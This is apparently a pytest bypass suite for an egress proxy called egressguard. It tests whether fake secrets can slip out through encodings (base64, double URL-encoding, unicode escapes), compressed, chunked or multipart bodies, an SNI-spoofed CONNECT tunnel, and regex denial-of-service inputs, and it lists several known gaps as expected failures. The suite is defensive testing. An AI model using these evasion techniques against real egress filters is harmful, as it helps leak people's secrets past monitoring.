"""Bypass suite: each test tries to get a fake secret past egressguard.

A test that passes means the technique is caught. A test marked `xfail(strict=True)` is a known, documented
gap (see docs/security/bypass-tests.md): it must keep failing, so that if the gap is ever closed the marker is
removed and the table updated. All values are fake.
"""

from __future__ import annotations

import base64
import gzip
import random
import socket
import ssl
import string
import time
import urllib.error
import urllib.request
import zlib
from pathlib import Path

import pytest
from conftest import MODEL, OTHER, TOOLS, StartProxy, send

from egressguard.eventlog import EventLog
from egressguard.fakes import FakeUpstream
from egressguard.policy import parse_policy
from egressguard.rules import Scanner, redact

AWS = "AKIAIOSFODNN7EXAMPLE"
EMAIL = "dev.user@example.com"
TOKEN = "fake-service-token-4242"
PASSTHROUGH = f"passthrough_hosts: [{MODEL}]\n"

DOCUMENTED_GAP = "documented gap: docs/security/bypass-tests.md"


def leaked(upstream: FakeUpstream, host: str, value: str) -> bool:
    return any(
        value in r["body"] or value in r["path"] or value in str(r["headers"])
        for r in upstream.requests_to(host)
    )


# ---- A. Encodings the scanner sees through ---------------------------------------------------------------


@pytest.mark.parametrize(
    ("text", "rule"),
    [
        (f'{{"config": "{AWS}"}}', "aws_access_key"),
        (f"key=({AWS});", "aws_access_key"),
        (f"export AWS_ACCESS_KEY_ID={AWS}\n", "aws_access_key"),
        (EMAIL.upper(), "email"),
        (EMAIL.replace("@", "%40"), "email"),
    ],
)
def test_caught_in_plain_and_simple_encodings(text: str, rule: str) -> None:
    assert rule in {f.rule for f in Scanner().scan(text, "body")}


def test_registered_secret_url_encoded_is_caught() -> None:
    secret = "p@ss word/with&chars-123"
    s = Scanner(registered=[secret])
    assert s.scan("v=p%40ss%20word%2Fwith%26chars-123", "url")
    assert s.scan("v=p%40ss+word%2Fwith%26chars-123", "body")


# ---- A'. Encodings it does not see through (known gaps) --------------------------------------------------


@pytest.mark.xfail(strict=True, reason=DOCUMENTED_GAP + " (base64)")
def test_gap_base64_encoded_key() -> None:
    assert Scanner().scan(base64.b64encode(AWS.encode()).decode(), "body")


@pytest.mark.xfail(strict=True, reason=DOCUMENTED_GAP + " (double URL-encoding)")
def test_gap_double_url_encoded_secret() -> None:
    assert Scanner(registered=["p@ssword-123456"]).scan("v=p%2540ssword-123456", "url")


@pytest.mark.xfail(strict=True, reason=DOCUMENTED_GAP + " (JSON unicode escape)")
def test_gap_json_unicode_escaped_email() -> None:
    assert Scanner().scan(EMAIL.replace("@", "\\u0040"), "body")


@pytest.mark.xfail(strict=True, reason=DOCUMENTED_GAP + " (value split across fields)")
def test_gap_key_split_across_two_headers() -> None:
    s = Scanner()
    assert s.scan(AWS[:10], "header:X-A") or s.scan(AWS[10:], "header:X-B")


@pytest.mark.xfail(strict=True, reason=DOCUMENTED_GAP + " (registered values are exact, case-sensitive)")
def test_gap_registered_secret_with_changed_case() -> None:
    assert Scanner(registered=[TOKEN]).scan(TOKEN.upper(), "body")


# ---- B. Body transports through the real proxy -----------------------------------------------------------


def test_brotli_body_is_decoded_and_blocked(proxy: StartProxy, upstream: FakeUpstream) -> None:
    brotli = pytest.importorskip("brotli")
    px = proxy()
    status, _ = send(
        f"https://{TOOLS}/up",
        proxy_port=px.proc.port,
        trust=px.trust,
        data=brotli.compress(f"k={AWS}".encode()),
        headers={"Content-Encoding": "br"},
    )
    assert status == 403
    assert not leaked(upstream, TOOLS, AWS)


def test_gzip_inside_gzip_is_not_forwarded(proxy: StartProxy, upstream: FakeUpstream) -> None:
    px = proxy()
    double = gzip.compress(gzip.compress(f"k={AWS}".encode()))
    status, _ = send(
        f"https://{TOOLS}/up",
        proxy_port=px.proc.port,
        trust=px.trust,
        data=double,
        headers={"Content-Encoding": "gzip, gzip"},
    )
    assert status == 403
    assert upstream.requests_to(TOOLS) == []


def test_body_in_an_unknown_content_encoding_is_not_forwarded(
    proxy: StartProxy, upstream: FakeUpstream
) -> None:
    # A body egressguard cannot decode cannot be inspected, so it must not go out (fail closed).
    px = proxy()
    status, body = send(
        f"https://{TOOLS}/up",
        proxy_port=px.proc.port,
        trust=px.trust,
        data=zlib.compress(f"k={AWS}".encode()),
        headers={"Content-Encoding": "x-custom-zlib"},
    )
    assert status == 403, body
    assert upstream.requests_to(TOOLS) == []


def test_a_byte_order_mark_does_not_hide_a_key(proxy: StartProxy, upstream: FakeUpstream) -> None:
    # A UTF-16 byte-order mark makes the body decode as UTF-16, which turns plain ASCII after it into other
    # characters. The key is still in the bytes on the wire.
    px = proxy()
    status, _ = send(
        f"https://{TOOLS}/up",
        proxy_port=px.proc.port,
        trust=px.trust,
        data=b"\xff\xfe" + f"k={AWS}".encode(),
        headers={"Content-Type": "application/octet-stream"},
    )
    assert status == 403
    assert not leaked(upstream, TOOLS, AWS)


def test_multipart_upload_is_inspected(proxy: StartProxy, upstream: FakeUpstream) -> None:
    px = proxy()
    boundary = "----egressguardtest"
    body = (
        f'--{boundary}\r\nContent-Disposition: form-data; name="file"; filename=".env"\r\n'
        f"Content-Type: text/plain\r\n\r\nAWS_ACCESS_KEY_ID={AWS}\r\n--{boundary}--\r\n"
    ).encode()
    status, _ = send(
        f"https://{TOOLS}/upload",
        proxy_port=px.proc.port,
        trust=px.trust,
        data=body,
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
    )
    assert status == 403
    assert upstream.requests_to(TOOLS) == []


def test_chunked_body_is_inspected(proxy: StartProxy, upstream: FakeUpstream) -> None:
    px = proxy()
    ctx = ssl.create_default_context(cafile=str(px.trust))
    p = f"http://127.0.0.1:{px.proc.port}"
    opener = urllib.request.build_opener(
        urllib.request.HTTPSHandler(context=ctx), urllib.request.ProxyHandler({"https": p})
    )
    chunks = iter([b"k=", AWS[:8].encode(), AWS[8:].encode()])  # no length: urllib sends it chunked
    req = urllib.request.Request(f"https://{TOOLS}/up", data=chunks, method="POST")
    with pytest.raises(urllib.error.HTTPError) as e:
        opener.open(req, timeout=15)
    assert e.value.code == 403
    e.value.close()
    assert upstream.requests_to(TOOLS) == []


def test_large_body_with_key_at_the_end(proxy: StartProxy, upstream: FakeUpstream) -> None:
    px = proxy()
    filler = ("lorem ipsum " * 700_000).encode()  # about 8 MB
    t0 = time.monotonic()
    status, _ = send(
        f"https://{TOOLS}/up", proxy_port=px.proc.port, trust=px.trust, data=filler + AWS.encode()
    )
    assert status == 403
    assert time.monotonic() - t0 < 30
    assert upstream.requests_to(TOOLS) == []


# ---- C. Passthrough and allowlist matching ---------------------------------------------------------------


def _connect_tunnel(proxy_port: int, connect_host: str, sni: str) -> ssl.SSLSocket:
    """CONNECT to one host through the proxy, then speak TLS claiming another name (SNI)."""
    raw = socket.create_connection(("127.0.0.1", proxy_port), timeout=15)
    raw.sendall(f"CONNECT {connect_host}:443 HTTP/1.1\r\nHost: {connect_host}:443\r\n\r\n".encode())
    reply = b""
    while b"\r\n\r\n" not in reply:
        reply += raw.recv(4096)
    assert b" 200" in reply.split(b"\r\n", 1)[0], reply
    ctx = ssl.create_default_context()
    ctx.minimum_version = ssl.TLSVersion.TLSv1_2
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE  # the attacker's own client accepts any certificate
    return ctx.wrap_socket(raw, server_hostname=sni)


def test_claiming_a_passthrough_name_does_not_open_an_uninspected_tunnel(
    proxy: StartProxy, upstream: FakeUpstream
) -> None:
    # Connect to a third-party host while claiming, in TLS SNI, to be the passthrough model host.
    px = proxy(PASSTHROUGH)
    try:
        s = _connect_tunnel(px.proc.port, OTHER, sni=MODEL)
        body = f"k={AWS}".encode()
        s.sendall(
            f"POST /up HTTP/1.1\r\nHost: {OTHER}\r\nContent-Length: {len(body)}\r\n".encode()
            + b"Connection: close\r\n\r\n"
            + body
        )
        reply = b""
        while chunk := s.recv(4096):
            reply += chunk
        s.close()
    except (OSError, ssl.SSLError):
        reply = b""  # a refused connection is also fine
    assert not leaked(upstream, OTHER, AWS), "the key reached the host through an uninspected tunnel"
    assert not reply or b" 403" in reply.split(b"\r\n", 1)[0], reply[:200]


def test_real_passthrough_still_works(proxy: StartProxy, upstream: FakeUpstream, pki: Path) -> None:
    px = proxy(PASSTHROUGH)
    status, _ = send(
        f"https://{MODEL}/v1", proxy_port=px.proc.port, trust=pki / "upstream-ca.pem", data=b"hi"
    )
    assert status == 200  # trusting only the real server's CA: still not decrypted


@pytest.mark.parametrize(
    ("host", "expected"),
    [
        ("api.model.test", True),
        ("API.MODEL.TEST", True),
        ("api.model.test.", True),
        ("api.model.test.evil.test", False),
        ("evil-api.model.test", False),
        ("api-model.test", False),
        ("127.0.0.1", False),
    ],
)
def test_passthrough_and_allowlist_host_matching(host: str, expected: bool) -> None:
    pol = parse_policy(
        {"passthrough_hosts": ["api.model.test"], "allow": [{"host": "api.model.test", "rules": ["email"]}]}
    )
    assert pol.is_passthrough(host) is expected
    assert pol.allowed(host, "email") is expected


# ---- D. Fail closed --------------------------------------------------------------------------------------


def test_requests_fail_when_the_proxy_is_gone(proxy: StartProxy, upstream: FakeUpstream) -> None:
    px = proxy()
    px.proc.stop()
    with pytest.raises(OSError):
        send(f"https://{TOOLS}/up", proxy_port=px.proc.port, trust=px.trust, data=f"k={AWS}".encode())
    assert upstream.requests_to(TOOLS) == []


# ---- E. Slow inputs (regex denial of service) ------------------------------------------------------------


@pytest.mark.parametrize(
    "text",
    [
        "a@" + "b." * 200_000 + "c",  # long domain that never ends in a valid TLD
        "a" * 400_000 + "@",  # long local part with no domain
        "x." * 200_000 + "@b.cc",
        "AKIA" * 100_000,
        "sk-" + "a" * 400_000,
        "-----BEGIN PRIVATE KEY-----" + "a" * 400_000,
    ],
)
def test_adversarial_input_is_scanned_quickly(text: str) -> None:
    s = Scanner(registered=[TOKEN], git_email=EMAIL, os_username="jdoe-laptop")
    t0 = time.monotonic()
    s.scan(text, "body")
    assert time.monotonic() - t0 < 2.0


def test_many_registered_secrets_on_a_large_body() -> None:
    rng = random.Random(7)
    secrets_ = ["".join(rng.choices(string.ascii_letters + string.digits, k=24)) for _ in range(1000)]
    s = Scanner(registered=secrets_)
    body = "".join(rng.choices(string.ascii_lowercase + " ", k=1_000_000))
    t0 = time.monotonic()
    s.scan(body, "body")
    assert time.monotonic() - t0 < 2.0


# ---- F. Properties over random secrets -------------------------------------------------------------------


def test_random_registered_secrets_are_found_redacted_and_never_logged(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv("EGRESSGUARD_HOME", str(tmp_path))
    log = EventLog(tmp_path / "l.jsonl", "prop")
    rng = random.Random(1234)
    alphabet = string.ascii_letters + string.digits + "-_.~"
    used: list[str] = []
    for _ in range(200):
        secret = "".join(rng.choices(alphabet, k=rng.randint(8, 48)))
        used.append(secret)
        before = "".join(rng.choices(string.ascii_lowercase + " ", k=rng.randint(0, 60)))
        after = "".join(rng.choices(string.ascii_lowercase + " ", k=rng.randint(0, 60)))
        text = f"{before} {secret} {after}"
        s = Scanner(registered=[secret])
        found = [f for f in s.scan(text, "body") if f.rule == "registered_secret"]
        assert found, secret
        cleaned = redact(text, found)
        assert secret not in cleaned
        assert not [f for f in s.scan(cleaned, "body") if f.rule == "registered_secret"]
        log.write("finding", rule="registered_secret", value=log.hash_value(secret))
    raw = (tmp_path / "l.jsonl").read_text(encoding="utf-8")
    assert "hmac:" in raw
    assert [s for s in used if s in raw] == []  # no generated secret appears in the log
